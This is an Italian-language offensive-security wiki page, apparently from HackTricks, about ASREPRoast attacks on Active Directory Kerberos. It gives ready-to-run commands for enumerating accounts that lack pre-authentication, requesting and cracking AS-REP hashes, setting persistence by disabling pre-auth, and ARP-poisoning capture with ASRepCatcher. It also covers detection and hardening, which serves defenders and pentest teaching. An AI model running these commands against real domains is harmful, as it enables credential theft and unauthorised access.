# ASREPRoast

{{#include ../../banners/hacktricks-training.md}}

## ASREPRoast

ASREPRoast è un attacco alla sicurezza che sfrutta gli utenti per i quali non è impostato l'attributo **Kerberos pre-authentication required**. In sostanza, questa vulnerabilità consente agli aggressori di richiedere l'autenticazione di un utente al Domain Controller (DC) senza conoscere la password dell'utente. Il DC risponde quindi con un messaggio crittografato con una chiave derivata dalla password dell'utente; gli aggressori possono tentare di decifrarlo offline per scoprire la password dell'utente.

I requisiti principali per questo attacco sono:

- **Assenza di pre-autenticazione Kerberos**: per gli utenti bersaglio questa funzionalità di sicurezza non deve essere abilitata.
- **Connessione al Domain Controller (DC)**: gli aggressori devono poter accedere al DC per inviare richieste e ricevere messaggi crittografati.
- **Account di dominio facoltativo**: disporre di un account di dominio consente agli aggressori di individuare più efficacemente gli utenti vulnerabili tramite query LDAP. Senza un account di questo tipo, gli aggressori devono indovinare i nomi utente.

#### <span class="translation-source-anchor" id="enumerating-vulnerable-users-need-domain-credentials"></span>Enumerazione degli utenti vulnerabili (sono necessarie credenziali di dominio)

```bash:Using Windows
Get-DomainUser -PreauthNotRequired -verbose #List vuln users using PowerView
```

```bash:Using Linux
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
```

#### <span class="translation-source-anchor" id="request-as_rep-message"></span>Richiesta del messaggio AS_REP

```bash:Using Linux
# Installed package entrypoint (same logic as GetNPUsers.py)
impacket-GetNPUsers -no-pass -usersfile usernames.txt -dc-ip <dc_ip> <domain>/ -format hashcat -outputfile hashes.asreproast
# Use domain creds to LDAP-enumerate roastable users and request them
impacket-GetNPUsers <domain>/<user>:<pass> -request -format hashcat -outputfile hashes.asreproast
# If you are running directly from the examples/ directory
python GetNPUsers.py -no-pass <domain>/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast
```

```bash:Using Windows
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast [/user:username] [/aes]
Get-ASREPHash -Username VPN114user -verbose #From ASREPRoast.ps1 (https://github.com/HarmJ0y/ASREPRoast)
```

> [!WARNING]
> Rubeus richiede **RC4** per impostazione predefinita, quindi l'ID evento **4768** mostra solitamente **tipo di pre-autenticazione 0** e **tipo di crittografia del ticket 0x17**. Se aggiungi **`/aes`** (o se RC4 è disabilitato per l'utente bersaglio), aspettati invece **tipi di crittografia AES** .<sup>[[2]](#references)</sup>

#### <span class="translation-source-anchor" id="quick-one-liners-linux"></span>Comandi rapidi in una riga (Linux)

- Prima enumera i potenziali bersagli (ad esempio, dai percorsi di compilazione trapelati) con l'enumerazione utenti Kerberos: `kerbrute userenum users.txt -d domain --dc dc.domain`
- Esegui il roasting di un intero elenco di nomi utente senza credenziali valide con NetExec: `netexec ldap <dc> -u users.txt -p '' --asreproast out.asreproast`<sup>[[3]](#references)[[4]](#references)</sup>
- Se invece hai le credenziali, lascia che NetExec interroghi LDAP e richieda tutti gli account vulnerabili al roasting: `netexec ldap <dc> -u <user> -p '<pass>' --asreproast out.asreproast [--kdcHost <dc_fqdn>]`<sup>[[3]](#references)</sup>
- Se l'output inizia con **`$krb5asrep$23$`**, decifralo con Hashcat **`-m 18200`**. Se inizia con **`$krb5asrep$17$`** o **`$krb5asrep$18$`**, è preferibile John **`--format=krb5asrep`**.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="cracking"></span>Decifratura

Non dare per scontato che ogni attacco AS-REP roasting usi RC4. Gli strumenti moderni possono restituire **RC4** (`$krb5asrep$23$`) o **AES** (`$krb5asrep$17$` / `$krb5asrep$18$`), a seconda del tipo di crittografia richiesto/negoziato. **`hashcat -m 18200`** è per **etype 23**, mentre **John** gestisce direttamente `krb5asrep` per i valori **17/18/23**.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
john --format=krb5asrep --wordlist=passwords_kerb.txt hashes.asreproast
hashcat -m 18200 -a 0 hashes.asreproast passwords_kerb.txt # RC4 / etype 23
```

### <span class="translation-source-anchor" id="persistence"></span>Persistenza

Imposta **preauth** come non richiesta per un utente per cui disponi di autorizzazioni **GenericAll** (o di autorizzazioni per scrivere proprietà):

```bash:Using Windows
# Toggle DONT_REQ_PREAUTH on (run it again to toggle it back off during cleanup)
Set-DomainObject -Identity <username> -XOR @{useraccountcontrol=4194304} -Verbose
```

```bash:Using Linux
# Enable ASREPRoastability
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 add uac -f DONT_REQ_PREAUTH 'target_user'
# Cleanup
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 remove uac -f DONT_REQ_PREAUTH 'target_user'
```

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Rilevamento e rafforzamento della sicurezza

Una **richiesta AS-REP riuscita senza preautenticazione** genera un evento **4768** sul DC con `Status=0x0` e `PreAuthType=0`; registra una richiesta, non dimostra che qualcuno abbia violato la risposta o compromesso l'account. Non richiedere RC4 nel rilevamento: `TicketEncryptionType=0x17` è un utile indicatore di crittografia debole, ma un aggressore può richiedere AES (valori del registro eventi `0x11`/`0x12`). In Windows Server 2016 e versioni successive, con l'aggiornamento cumulativo del 14 gennaio 2025 (o successivo), la versione 2 dell'evento 4768 espone anche `ClientAdvertizedEncryptionTypes`, i tipi di crittografia supportati dall'account/DC e le chiavi disponibili.<sup>[[5]](#references)</sup>

Un'indagine pratica segnala un client che pubblicizza solo RC4 mentre l'account dispone di chiavi AES, quindi correla le raffiche di richieste provenienti da un singolo IP sorgente per diversi utenti senza preautenticazione. Definisci le eccezioni legittime di base invece di generare un avviso per ogni evento `PreAuthType=0`.

Per attribuire l'origine, normalizza il campo `IpAddress` (che può contenere indirizzi IPv4 mappati in `::ffff:`) e confrontane l'intervallo temporale con gli eventi 4769 relativi ai ticket di servizio o 5140 relativi all'accesso alle condivisioni. Questi eventi possono indicare account attivi dallo stesso indirizzo, ma una richiesta AS-REP senza preautenticazione non richiede un account autenticato. Host condivisi, NAT, proxy e sessioni multiple fanno sì che la corrispondenza di un IP **non** identifichi la persona o l'account che ha inviato l'AS-REQ. Considera gli account correlati come piste investigative e verifica le informazioni con prove provenienti dagli endpoint o dalla rete.<sup>[[5]](#references)[[7]](#references)[[8]](#references)</sup>

La soluzione duratura consiste nel deselezionare **Non richiedere la preautenticazione Kerberos** per ogni utente che non ne ha strettamente bisogno e nel cambiare le password degli account esposte. Se non è possibile rimuovere un'eccezione, usa una password lunga e generata casualmente e assegna privilegi minimi. Disabilitare RC4 aumenta il costo del cracking, ma non elimina la possibilità di attacchi di tipo roast, perché le risposte AS-REP AES restano violabili offline.<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="asreproast-without-credentials"></span>ASREProast senza credenziali

Un aggressore in grado di intercettare il traffico può catturare l'AS-REP restituito durante un normale scambio AS con preautenticazione e formattarne la parte crittografata per tentare il cracking offline. A differenza del classico ASREPRoasting, non richiede `DONT_REQ_PREAUTH`; tuttavia, consente di ottenere solo gli account il cui scambio Kerberos viene effettivamente intercettato. **ASRepCatcher** ottiene questa posizione usando per impostazione predefinita l'avvelenamento ARP unidirezionale, oppure può acquisire il traffico di un'altra tecnica MitM con `--disable-spoofing`.<sup>[[6]](#references)</sup>\
Se ti interessa il trucco correlato che non richiede credenziali e restituisce un **ticket di servizio** anziché un **TGT** da un'entità principale senza preautenticazione, consulta [Kerberoast](kerberoast.md).

In modalità `relay`, [ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher) inoltra gli AS-REQ intercettati e forza **RC4** se entrambe le parti lo consentono ancora. La modalità `listen` non modifica i pacchetti e quindi acquisisce il tipo di crittografia negoziato dal client e dal DC. Quando possibile, limita l'avvelenamento con `-t`/`-tf` invece di intervenire sull'intera subnet.<sup>[[6]](#references)</sup>

```bash
# Actively acting as a proxy between the clients and the DC, forcing RC4 downgrade if supported
ASRepCatcher relay -dc $DC_IP

# Disabling ARP spoofing, the mitm position must be obtained differently
ASRepCatcher relay -dc $DC_IP --disable-spoofing

# Passive listening of AS-REP packets, no packet alteration
ASRepCatcher listen

# Scope targets and save directly in Hashcat format
ASRepCatcher relay -dc $DC_IP -t 192.168.1.0/24 -outfile hashes.asreproast -format hashcat
```

---



---

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Attacco AS-REP Roasting – ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/as-rep-roasting-using-rubeus-and-hashcat)
- [2] [Roasting degli AS-REP AES – MWR CyberSec](https://mwrcybersec.com/roasting-aes-as-reps)
- [3] [Wiki NetExec – ASREPRoast](https://www.netexec.wiki/ldap-protocol/asreproast)
- [4] [0xdf – HTB Bruno (AS-REP roast → ZipSlip → dirottamento di DLL)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [5] [Microsoft – Evento 4768: è stato richiesto un ticket di autenticazione Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [6] [Yaxxine7 – ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher)
- [7] [Microsoft – Evento di sicurezza 4769](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [8] [Microsoft – Evento di sicurezza 5140](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5140)
{{#include ../../banners/hacktricks-training.md}}
